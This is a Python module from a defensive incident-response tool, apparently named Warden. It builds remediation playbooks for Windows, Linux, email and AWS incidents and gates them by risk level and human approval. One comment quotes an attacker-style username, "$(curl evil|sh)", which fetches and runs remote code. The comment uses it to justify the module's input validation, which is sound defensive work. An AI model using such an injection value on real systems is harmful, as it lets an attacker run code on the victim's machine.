"""Ready-to-run response playbooks (spec 3.6) and the human-in-the-loop policy (spec 8).

Risk levels:
  * ``safe``           — reversible, narrow (e.g. block one outside address).
                         One click, but still only after the user clicks.
  * ``needs_approval`` — reversible but disruptive (e.g. pause a user). The UI
                         shows the consequence and asks for explicit approval.
  * ``manual_only``    — destructive or judgement calls (deleting resources,
                         restoring backups, MFA roll-out). Warden never runs
                         these; it gives a guide instead.

Execution (``AwsResponder``) is dry-run unless ``WARDEN_ENABLE_LIVE_ACTIONS=1``.
In live mode it uses the default AWS credential chain (an assumed IAM role) —
no long-term credentials are stored by Warden.

Note: AWS Security Groups are allow-only and cannot express "deny this IP".
Blocking therefore uses a Network ACL deny rule (``WARDEN_NACL_ID``) or a WAF
IP set (``WARDEN_WAF_IPSET``), whichever is configured.
"""
from __future__ import annotations

import hashlib
import ipaddress
import logging
import os
import re
import shlex
from datetime import datetime, timezone

from .schema import Action, Incident, Severity, EMAIL_SOURCES
from .triage import features

log = logging.getLogger(__name__)


def _aid(inc_id: str, kind: str, target: str) -> str:
    return "act-" + hashlib.sha256(f"{inc_id}|{kind}|{target}".encode()).hexdigest()[:10]


# Names in these commands come from the logs, and an attacker chooses them: a failed SSH sign-in as the user
# "$(curl evil|sh)" really ends up in auth.log. A command is only written when every name is plain;
# otherwise the step is shown without a command, so nobody pastes attacker text into a terminal.
_PLAIN = re.compile(r"^[\w.@\-]{1,64}$")            # Linux user/group/service names, e-mail accounts
_PLAIN_WIN = re.compile(r"^[\w.@\- ()]{1,80}$")    # Windows also allows spaces and brackets (inside quotes)
UNSAFE_NOTE = (" Warden did not write a command for this, because the name contains unusual characters "
               "(this can be on purpose, to trick you into running something). Do it by hand instead.")


def plain(value, windows: bool = False) -> bool:
    v = str(value or "")
    return bool((_PLAIN_WIN if windows else _PLAIN).match(v)) and not v.startswith("-") and v.strip() == v


_PLAIN_PATH = re.compile(r"^[A-Za-z]:\\[\w .()\-\\]{0,240}$")   # C:\folder\file.exe, nothing that can break quotes
_PLAIN_TASK = re.compile(r"^\\?[\w .()\-\\]{1,200}$")


def plain_path(value) -> bool:
    return bool(_PLAIN_PATH.match(str(value or "")))


def plain_task(value) -> bool:
    return bool(_PLAIN_TASK.match(str(value or "")))


def plain_ip(value) -> bool:
    try:
        ipaddress.ip_address(str(value))
        return True
    except ValueError:
        return False


def _host_actions(inc: Incident, f, compromised: bool) -> list[Action]:
    """Response steps for computers (Windows, Linux, Wazuh agents). Warden does not act on the computer
    itself, so these are manual steps with the exact command to run (as administrator / with sudo)."""
    acts: list[Action] = []
    windows = any(e.source_type == "windows" or isinstance((e.raw.get("data") or {}).get("win"), dict)
                  for e in inc.events)

    def add(kind, target, title, explanation, command, names=(), fix=None):
        names = names or (target,)
        ok = all(plain_ip(n) if kind.endswith("block_ip") else plain(n, windows) for n in names)
        acts.append(Action(id=_aid(inc.id, kind, target), kind=kind, target=target, title=title,
                           explanation=explanation if ok else explanation.split(" Undo with:")[0] + UNSAFE_NOTE,
                           risk="manual_only", command=command if ok else None,
                           fix=fix if ok else None, fix_param=target if ok and fix else ""))
    q = shlex.quote

    ips = sorted({e.actor.ip for e in inc.events if e.actor.ip and "auth_failure" in e.tags})
    if (compromised or f.brute_force) and ips:
        for ip in ips[:3]:
            if windows:
                add("win_block_ip", ip, f"Block {ip} in Windows Firewall",
                    "Stops that computer from connecting to this one. Undo by deleting the rule.",
                    f'netsh advfirewall firewall add rule name="Warden block {ip}" dir=in action=block remoteip={ip}')
            else:
                add("host_block_ip", ip, f"Block {ip} on this computer's firewall",
                    f"Stops that address from connecting. Undo with: sudo iptables -D INPUT -s {ip} -j DROP",
                    f"sudo iptables -I INPUT -s {ip} -j DROP")
    if compromised:
        broken_into = sorted({e.actor.name for e in inc.events
                              if e.actor.name and ("success_after_failures" in e.tags or "repeated_failures" in e.tags)})
        for name in broken_into[:2]:
            if not windows:
                add("host_lock_user", name, f"Lock the “{name}” account for now",
                    f"Stops password sign-ins and ends its open sessions. Unlock later with: sudo usermod -U {q(name)}",
                    f"sudo usermod -L {q(name)} && sudo pkill -KILL -u {q(name)}")
                continue
            add("win_disable_user", name, f"Turn off the “{name}” account for now",
                "Signs the intruder out at the next check and stops new sign-ins. Turn it back on after changing the password.",
                f'net user "{name}" /active:no', fix="disable_account")
            add("win_reset_password", name, f"Give “{name}” a new, long password",
                "Do this before turning the account back on.", f'net user "{name}" *')
    for acc in f.new_accounts:
        if windows:
            add("win_disable_new_user", acc, f"Turn off the new account “{acc}” if nobody on your team created it",
                "It can no longer sign in; its files stay, and you can turn it back on.", f'net user "{acc}" /active:no',
                fix="disable_account")
            add("win_remove_user", acc, f"Remove the new account “{acc}” once you are sure",
                "Deleting can't be undone, so check first.", f'net user "{acc}" /delete')
        else:
            add("host_remove_user", acc, f"Remove the new account “{acc}” if nobody on your team created it",
                "This also deletes its home folder and can't be undone, so check first.", f"sudo userdel -r {q(acc)}")
    if windows:
        for m in f.admin_members:
            add("win_remove_admin", m, f"Take admin rights away from “{m}” if that wasn't planned",
                "They keep their account but lose control of the computer.", f'net localgroup Administrators "{m}" /delete',
                fix="remove_admin")
    else:
        pairs = {}
        for e in inc.events:
            if "admin_granted" in e.tags and e.raw.get("member"):
                pairs.setdefault(e.raw["member"], (e.resource or "group:sudo").split(":", 1)[-1])
        for m, group in pairs.items():
            add("host_remove_admin", m, f"Take admin (sudo) rights away from “{m}” if that wasn't planned",
                "They keep their account but can no longer run commands as root.", f"sudo gpasswd -d {q(m)} {q(group)}",
                names=(m, group))
    for s in f.new_services:
        if windows:
            add("win_check_service", s, f"Check the new service “{s}”",
                "See what program it runs. If you don't recognise it, stop and remove it.",
                f"sc qc \"{s}\"\nsc stop \"{s}\"\nsc delete \"{s}\"")
        else:
            add("host_check_service", s, f"Check the newly enabled service “{s}”",
                "See what program it runs. If you don't recognise it, stop it and keep it from starting again.",
                f"systemctl cat {q(s)}\nsudo systemctl disable --now {q(s)}")
    if not windows and f.brute_force and not compromised:
        add("host_ssh_keys", "ssh", "Allow only SSH keys, not passwords",
            "Password guessing can't work if passwords are switched off.",
            "sudo sed -i 's/^#\\?PasswordAuthentication.*/PasswordAuthentication no/' /etc/ssh/sshd_config && sudo systemctl reload ssh")
    tags = {t for e in inc.events for t in e.tags}
    if windows:
        acts += _windows_defense_actions(inc, f, tags)
    if f.remote_desktop and (compromised or f.brute_force or "rdp_from_internet" in tags):
        add("win_disable_rdp", "rdp", "Turn off Remote Desktop if you don't use it",
            "Most password-guessing on Windows comes through Remote Desktop.",
            'reg add "HKLM\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 1 /f')
    if f.logging_disabled:
        if windows:
            add("win_check_log", "security log", "Find out who cleared the security log",
                "Clearing the log hides what happened before. Ask the person shown above; if it wasn't them, treat the computer as compromised.",
                "wevtutil gli Security")
        else:
            add("host_check_log", "logs", "Find out who deleted the logs",
                "Deleting logs hides what happened before. This lists the last commands run with sudo; if it wasn't someone on your team, treat the computer as compromised.",
                "sudo journalctl _COMM=sudo --since -1d --no-pager | tail -n 30")
    return acts


def _stoppable(path: str) -> bool:
    """A program file Warden may stop: a full .exe path outside Windows' own folder and not Warden."""
    p = str(path or "")
    low = p.lower()
    return (bool(re.fullmatch(r"[a-z]:\\[^\"<>|*?']{1,250}\.exe", low)) and not low.startswith("c:\\windows\\")
            and "\\warden\\" not in low and not re.search(r"\\python[\w.]*\.exe$", low))


def _programs_to_stop(inc: Incident) -> list[str]:
    """Programs in this story that did something only attackers or harmful programs do (and were not blocked)."""
    out = []
    for e in inc.events:
        if e.severity.rank < Severity.medium.rank or set(e.tags) & {"asr_block", "cfa_block", "netprot_block", "warden_task"}:
            continue
        if not (e.raw.get("command_rule") or "building_block" in e.tags):
            continue
        d = e.raw.get("data") or {}
        p = str(d.get("SourceImage") or d.get("Image") or d.get("NewProcessName") or "")
        if _stoppable(p) and p not in out:
            out.append(p)
    return out[:3]


def _windows_defense_actions(inc: Incident, f, tags: set) -> list[Action]:
    """Steps for Defender findings, ransomware signs, suspicious scheduled tasks. Run in PowerShell as administrator."""
    acts: list[Action] = []

    def add(kind, target, title, explanation, command, fix=None, param=""):
        acts.append(Action(id=_aid(inc.id, kind, target), kind=kind, target=target, title=title,
                           explanation=explanation, risk="manual_only", command=command, fix=fix, fix_param=param))

    def add_checked(kind, target, title, explanation, command, ok, fix=None, param=""):
        acts.append(Action(id=_aid(inc.id, kind, target), kind=kind, target=target, title=title,
                           explanation=explanation if ok else explanation + UNSAFE_NOTE,
                           risk="manual_only", command=command if ok else None, fix=fix if ok else None,
                           fix_param=param if ok else ""))

    host = (f.hosts or ["this computer"])[0]
    if tags & {"ransomware_signs", "ransomware_prep", "ransomware", "malware_not_removed", "credential_dumping"}:
        add("win_isolate", host, f"Cut {host} off the network now",
            "Stops it from reaching your other computers, shared drives and the internet. Do not turn the computer "
            "off. “Do it for me” keeps Warden connected, so Warden still sees the computer and can reconnect it. "
            "By hand, this cuts everything (Warden too); turn the network back on later with: "
            "Get-NetAdapter | Enable-NetAdapter -Confirm:$false",
            "Get-NetAdapter | Disable-NetAdapter -Confirm:$false", fix="isolate")
        add("win_reconnect", host, f"Reconnect {host}", "Removes Warden's network block. Do it only once the "
            "problem is dealt with (Defender's scan found nothing more, the program is gone).",
            "Remove-NetFirewallRule -Group 'Warden isolation'", fix="reconnect")
    for prog in _programs_to_stop(inc):
        add("win_stop_program", prog, f"Stop {prog.rsplit(chr(92), 1)[-1]} and have Defender check it",
            "Stops every running copy and asks Defender to check the file; Defender removes it if it is harmful.",
            f"Get-Process | Where-Object {{ $_.Path -eq '{prog}' }} | Stop-Process -Force\nStart-MpScan -ScanType CustomScan -ScanPath '{prog}'",
            fix="stop_program", param=prog)
    if tags & {"asr_block", "cfa_block", "netprot_block"}:
        for prog in sorted({str(e.raw.get("file") or "") for e in inc.events
                            if set(e.tags) & {"asr_block", "cfa_block", "netprot_block"}}):
            if _stoppable(prog) and prog not in _programs_to_stop(inc):
                add("win_stop_program", prog, f"Stop {prog.rsplit(chr(92), 1)[-1]} and have Defender check it",
                    "If you do not know this program: stops it and asks Defender to check the file (Defender "
                    "removes it if it is harmful).",
                    f"Get-Process | Where-Object {{ $_.Path -eq '{prog}' }} | Stop-Process -Force\nStart-MpScan -ScanType CustomScan -ScanPath '{prog}'",
                    fix="stop_program", param=prog)
            if _stoppable(prog):
                add("win_allow_program", prog, f"Let {prog.rsplit(chr(92), 1)[-1]} work",
                    "Only if you know and trust this program: Defender's extra protections will no longer stop it "
                    "(its virus checks still apply).",
                    f"Add-MpPreference -AttackSurfaceReductionOnlyExclusions '{prog}'\n"
                    f"Add-MpPreference -ControlledFolderAccessAllowedApplications '{prog}'", fix="allow_program", param=prog)
    if "protection_off" in tags:
        add("win_protect_again", host, "Switch Defender's extra protections back on",
            "Switches the 3 always-safe protections on again and puts the others back in test mode.",
            "Add-MpPreference -AttackSurfaceReductionRules_Ids 9e6c4e1f-7d60-472f-ba1a-a39ef669e4b2 "
            "-AttackSurfaceReductionRules_Actions Enabled", fix="protect_start")
    if tags & {"malware", "defender_off", "defender_tamper", "defender_exclusion", "suspicious_task", "protection_off",
               "script_bad_signs", "ransomware_signs", "ransomware_prep", "warden_tampered"}:
        if "defender_off" in tags:
            add("win_defender_on", host, "Turn Microsoft Defender's protection back on",
                "Switches real-time protection on again.", "Set-MpPreference -DisableRealtimeMonitoring $false",
                fix="defender_realtime_on")
        add("win_full_scan", host, "Run a full Microsoft Defender scan",
            "Checks every file on the computer. It can take an hour; the computer stays usable.",
            "Start-MpScan -ScanType FullScan", fix="full_scan")
        if "malware_not_removed" in tags:
            add("win_offline_scan", host, "Run Defender's offline scan",
                "Restarts the computer and scans before Windows starts, where harmful programs cannot hide. Save your work first.",
                "Start-MpWDOScan")
    for e in inc.events:
        if "defender_exclusion" in e.tags and e.raw.get("excluded"):
            ex = str(e.raw["excluded"])
            kind = {"extensions": "ExclusionExtension", "processes": "ExclusionProcess", "ipaddresses": "ExclusionIpAddress",
                    "asr": "AttackSurfaceReductionOnlyExclusions"}.get(e.raw.get("excluded_kind") or "", "ExclusionPath")
            ok = plain_path(ex) if kind in ("ExclusionPath", "ExclusionProcess", "AttackSurfaceReductionOnlyExclusions") else plain(ex, True)
            add_checked("win_remove_exclusion", ex, "Remove the Defender exclusion",
                        "Defender will check it again. Do this if you did not add the exclusion yourself.",
                        f"Remove-MpPreference -{kind} '{ex}'", ok, fix="remove_exclusion", param=ex)
        if "suspicious_task" in e.tags:
            task = e.resource.split(":", 1)[-1]
            ok = plain_task(task)
            add_checked("win_task_look", task, "Look at the scheduled task",
                        "Shows what it runs and who made it.", f'schtasks /query /tn "{task}" /v /fo list', ok)
            add_checked("win_task_delete", task, "Delete the scheduled task",
                        "Stops it from running again. Only if you do not recognise it.", f'schtasks /delete /tn "{task}" /f', ok,
                        fix=None if "warden" in task.lower() else "delete_task", param=task)
    if "warden_tampered" in tags and not any(a.kind == "win_warden_back" for a in acts):
        add("win_warden_back", host, "Turn Warden back on",
            "Double-click Install-Warden.bat in the Warden folder (or reinstall Warden-Setup.exe). Your data is kept.", None)
    return acts


def _email_actions(inc: Incident, f) -> list[Action]:
    """Manual steps for Google Workspace / Microsoft 365 (Warden never changes the mailbox itself)."""
    acts: list[Action] = []
    google = any(e.source_type == "google_workspace" for e in inc.events)
    concern = ("success_after_failures", "suspicious_signin", "account_compromised", "mail_forwarding", "mfa_disabled",
               "mail_hiding_rule", "mfa_denied", "recovery_changed", "repeated_failures", "new_location")
    accounts = list(dict.fromkeys(e.actor.name for e in inc.events if e.actor.name and any(t in e.tags for t in concern)))
    accounts = accounts[:2] or f.actor_names[:1]
    tags = {t for e in inc.events for t in e.tags}

    def add(kind, target, title, explanation, command):
        ok = command.startswith("https://") or plain(target)
        acts.append(Action(id=_aid(inc.id, kind, target), kind=kind, target=target, title=title,
                           explanation=explanation if ok else explanation + UNSAFE_NOTE,
                           risk="manual_only", command=command if ok else None))
    for acc in accounts:
        if google:
            add("email_reset", acc, f"Reset the password of {acc} and sign it out everywhere",
                "Google Admin console → Users → the person → Reset password. Then under Security choose “Sign-in cookies: Reset”.",
                "https://admin.google.com/ac/users")
        else:
            add("email_reset", acc, f"Reset the password of {acc} and sign it out everywhere",
                "Microsoft 365 admin center → Users → Active users → the person → Reset password, then “Sign out of all sessions”.",
                "https://admin.microsoft.com/#/users")
        if tags & {"mail_forwarding", "mail_hiding_rule"}:
            if google:
                add("email_forwarding", acc, f"Remove forwarding and filters from {acc}",
                    "In that person's Gmail: Settings → See all settings → Forwarding and POP/IMAP → Disable forwarding. Also check Filters.",
                    "https://mail.google.com/mail/u/0/#settings/fwdandpop")
            else:
                add("email_forwarding", acc, f"Remove forwarding and suspicious inbox rules from {acc}",
                    "Run in Exchange Online PowerShell (first: Install-Module ExchangeOnlineManagement). It lists the rules, removes those "
                    "that forward or delete mail, and clears mailbox forwarding.",
                    f"Connect-ExchangeOnline\nGet-InboxRule -Mailbox {acc} | Format-List Name,ForwardTo,RedirectTo,DeleteMessage\n"
                    f"Get-InboxRule -Mailbox {acc} | Where-Object {{ $_.ForwardTo -or $_.ForwardAsAttachmentTo -or $_.RedirectTo -or $_.DeleteMessage }} | Remove-InboxRule -Confirm:$false\n"
                    f"Set-Mailbox {acc} -ForwardingSmtpAddress $null -ForwardingAddress $null")
    if tags & {"mfa_disabled", "no_mfa", "mfa_denied", "account_compromised", "suspicious_signin"} or f.successes_after_failures:
        add("email_mfa", "all", "Turn on two-step verification for everyone",
            ("Admin console → Security → 2-Step Verification → Allow, then Enforce." if google else
             "Microsoft Entra admin center → Identity → Overview → Properties → Manage security defaults → Enabled."),
            "https://admin.google.com/ac/security/2sv" if google else "https://entra.microsoft.com")
    for e in inc.events:
        if "admin_granted" in e.tags:
            member = e.raw.get("member") or "the new admin"
            add("email_admin", str(member), f"Check the new admin role given to {member}",
                "If nobody on your team planned it, remove the role: admin center → Users → the person → Manage roles.",
                "https://admin.google.com/ac/users" if google else "https://admin.microsoft.com/#/users")
            break
    return acts


def generate(inc: Incident) -> list[Action]:
    v = inc.verdict
    if v is None or v.severity in (Severity.false_positive, Severity.low):
        return []
    f = features(inc)
    if inc.events and all(e.source_type in EMAIL_SOURCES for e in inc.events):
        return _email_actions(inc, f)
    if f.on_host:
        compromised_host = v.severity.rank >= Severity.high.rank and (f.successes_after_failures or f.new_location)
        return _host_actions(inc, f, bool(compromised_host))
    acts: list[Action] = []
    compromised = v.severity.rank >= Severity.high.rank and (f.successes_after_failures or f.new_location)

    for ip in f.attacker_ips:
        acts.append(Action(id=_aid(inc.id, "block_ip", ip), kind="block_ip", target=ip,
                           title="Block the attacker's address",
                           explanation="Stops them from reaching any of your servers. Completely safe, and you can undo it.",
                           risk="safe"))
    if f.brute_force and not f.attacker_ips:
        for en in inc.enrichments:
            if en.kind == "ip" and not en.known_benign:
                acts.append(Action(id=_aid(inc.id, "block_ip", en.indicator), kind="block_ip", target=en.indicator,
                                   title="Block the address that is guessing passwords",
                                   explanation="Safe and reversible.", risk="safe"))

    if compromised:
        for name in f.actor_names:
            acts.append(Action(id=_aid(inc.id, "suspend_user", name), kind="suspend_user", target=name,
                               title=f"Pause the “{name}” account",
                               explanation="Kicks the attacker out right away. Note: the real owner can't sign in "
                                           "until you turn it back on.",
                               risk="needs_approval"))
        full_keys = {e.actor.access_key_id for e in inc.events if e.actor.access_key_id}
        for k in sorted(full_keys):
            if k.startswith("AKIA"):  # long-term keys only; ASIA session keys die with the session
                acts.append(Action(id=_aid(inc.id, "disable_access_key", k), kind="disable_access_key", target=k,
                                   title="Turn off the app password (access key) the attacker used",
                                   explanation="Any program using this key will stop working until you create a new one.",
                                   risk="needs_approval"))
        for n in inc.graph.get("nodes", []):
            if n["kind"] == "access_key" and n["state"] == "at_risk":
                acts.append(Action(id=_aid(inc.id, "rotate_key_guide", n["label"]), kind="rotate_key_guide",
                                   target=n["label"], title="Replace this account's long-term access key",
                                   explanation="The attacker could reach it from this account. Create a new key, update "
                                               "your apps, then delete the old one.", risk="manual_only"))
    if f.no_mfa or compromised:
        acts.append(Action(id=_aid(inc.id, "enable_mfa_guide", "all"), kind="enable_mfa_guide", target="all users",
                           title="Turn on two-step sign-in for every account",
                           explanation="A manual step that prevents this from happening again. We'll guide you through it.",
                           risk="manual_only"))
    if f.open_to_world_ports and not set(f.open_to_world_ports) <= {80, 443}:
        acts.append(Action(id=_aid(inc.id, "revoke_open_rule", "sg"), kind="revoke_open_rule", target="security group",
                           title="Close the port that was opened to the internet",
                           explanation="Removes the 0.0.0.0/0 rule. Anyone relying on it will lose access.",
                           risk="needs_approval"))
    if f.logging_disabled:
        acts.append(Action(id=_aid(inc.id, "restore_logging", "trail"), kind="restore_logging", target="CloudTrail",
                           title="Turn audit logging back on", explanation="Safe — restores your visibility.",
                           risk="safe"))
    if f.impact:
        acts.append(Action(id=_aid(inc.id, "restore_backup_guide", "resources"), kind="restore_backup_guide",
                           target="deleted resources", title="Restore deleted resources from backup",
                           explanation="Warden never deletes or restores resources by itself.", risk="manual_only"))
    # de-duplicate, keep order
    seen, out = set(), []
    for a in acts:
        if a.id not in seen:
            seen.add(a.id)
            out.append(a)
    return out


GUIDES = {
    "enable_mfa_guide": "IAM → Users → (user) → Security credentials → Assign MFA device. To enforce for everyone, "
                        "attach a policy that denies all actions when aws:MultiFactorAuthPresent is false.",
    "rotate_key_guide": "Create a new access key, deploy it to the apps that need it, confirm they work, then "
                        "deactivate and delete the old key.",
    "restore_backup_guide": "Identify the latest clean backup or snapshot, restore to a new resource, verify, then switch over.",
}


class PolicyError(PermissionError):
    pass


class AwsResponder:
    """Executes approved actions. Dry-run by default; describes the exact API calls."""

    def __init__(self, live: bool | None = None):
        self.live = live if live is not None else os.getenv("WARDEN_ENABLE_LIVE_ACTIONS") == "1"

    def plan(self, a: Action) -> str:
        if a.kind == "block_ip":
            if os.getenv("WARDEN_WAF_IPSET"):
                return f"wafv2.update_ip_set(add {a.target}/32 to {os.environ['WARDEN_WAF_IPSET']})"
            nacl = os.getenv("WARDEN_NACL_ID", "<WARDEN_NACL_ID>")
            return f"ec2.create_network_acl_entry(NetworkAclId={nacl}, RuleAction=deny, CidrBlock={a.target}/32, Egress=False)"
        if a.kind == "suspend_user":
            return f"iam.put_user_policy(UserName={a.target}, PolicyName=WardenQuarantine, Deny *)"
        if a.kind == "disable_access_key":
            return f"iam.update_access_key(AccessKeyId={a.target}, Status=Inactive)"
        if a.kind == "revoke_open_rule":
            return "ec2.revoke_security_group_ingress(<rule with 0.0.0.0/0>)"
        if a.kind == "restore_logging":
            return "cloudtrail.start_logging(Name=<trail>)"
        return GUIDES.get(a.kind, "manual step")

    def execute(self, a: Action) -> str:
        if a.risk == "manual_only":
            raise PolicyError("This step is manual by design; Warden only provides the guide.")
        plan = self.plan(a)
        if not self.live:
            return f"DRY RUN — would call: {plan}"
        import boto3  # optional dependency, only needed for live actions

        if a.kind == "block_ip":
            if os.getenv("WARDEN_WAF_IPSET"):
                name, ipset_id, scope = os.environ["WARDEN_WAF_IPSET"].split("|")
                waf = boto3.client("wafv2")
                cur = waf.get_ip_set(Name=name, Id=ipset_id, Scope=scope)
                addrs = set(cur["IPSet"]["Addresses"]) | {f"{a.target}/32"}
                waf.update_ip_set(Name=name, Id=ipset_id, Scope=scope, Addresses=sorted(addrs), LockToken=cur["LockToken"])
            else:
                ec2 = boto3.client("ec2")
                nacl_id = os.environ["WARDEN_NACL_ID"]
                entries = ec2.describe_network_acls(NetworkAclIds=[nacl_id])["NetworkAcls"][0]["Entries"]
                used = {e["RuleNumber"] for e in entries if not e["Egress"]}
                rule = next(n for n in range(1, 100) if n not in used)  # low numbers evaluate first
                ec2.create_network_acl_entry(NetworkAclId=nacl_id, RuleNumber=rule, Protocol="-1", RuleAction="deny",
                                             Egress=False, CidrBlock=f"{a.target}/32")
        elif a.kind == "suspend_user":
            import json as _json
            boto3.client("iam").put_user_policy(
                UserName=a.target, PolicyName="WardenQuarantine",
                PolicyDocument=_json.dumps({"Version": "2012-10-17", "Statement": [
                    {"Effect": "Deny", "Action": "*", "Resource": "*"}]}))
        elif a.kind == "disable_access_key":
            iam = boto3.client("iam")
            user = iam.get_access_key_last_used(AccessKeyId=a.target)["UserName"]
            iam.update_access_key(UserName=user, AccessKeyId=a.target, Status="Inactive")
        elif a.kind == "restore_logging":
            ct = boto3.client("cloudtrail")
            for t in ct.describe_trails()["trailList"]:
                ct.start_logging(Name=t["TrailARN"])
        else:
            raise PolicyError(f"No automated executor for {a.kind}; please do it manually.")
        return f"Done at {datetime.now(timezone.utc).isoformat(timespec='seconds')}: {plan}"

    @staticmethod
    def undo_hint(a: Action) -> str:
        return {
            "block_ip": "Delete the NACL entry / remove the address from the WAF IP set.",
            "suspend_user": "Delete the inline policy WardenQuarantine from the user.",
            "disable_access_key": "Set the access key back to Active.",
        }.get(a.kind, "")
